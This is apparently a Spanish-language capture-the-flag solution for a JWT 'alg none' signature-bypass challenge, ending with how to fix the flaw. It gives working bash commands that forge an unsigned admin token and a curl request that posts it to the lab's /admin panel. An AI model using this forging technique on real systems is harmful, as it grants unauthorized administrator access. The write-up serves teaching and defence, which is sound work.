# Solución: JWT Bypass: Algorithm Confusion

## Vulnerabilidad

Verificación de firma rota en JWT (CWE-347). El servidor decodifica el token aceptando el algoritmo
`none` y con `verify_signature: False`: se cree cualquier contenido del token sin comprobar la firma.
Basta con escribir `"role": "admin"` en los datos.

## Herramientas

`base64` y `curl`, o jwt.io / la extensión JWT Editor de Burp Suite.

## Pasos

1. Inicia sesión como `guest` / `guest`. La página muestra tu token, con `"role": "user"`.
2. Construye un token sin firma. Cada parte va en base64url sin el relleno `=`:

   ```bash
   b64() { base64 | tr -d '=\n' | tr '+/' '-_'; }
   H=$(printf '{"alg":"none","typ":"JWT"}' | b64)
   P=$(printf '{"sub":"guest","role":"admin"}' | b64)
   TOKEN="$H.$P."          # la firma va vacía, pero el punto final se mantiene
   ```

3. Envíalo al panel de administración:

   ```bash
   curl -X POST http://<IP>/admin --data-urlencode "token=$TOKEN"
   ```

   La respuesta "ADMIN ACCESS GRANTED" incluye la flag.

## La flag

Cambia en cada instancia: tiene la forma `CTF{..._<16 caracteres hexadecimales>}`.

## Cómo se corrige

Verificar siempre la firma y fijar en el servidor la lista de algoritmos aceptados
(`algorithms=["HS256"]`), sin `none`. La clave secreta tampoco debe estar escrita en el código.
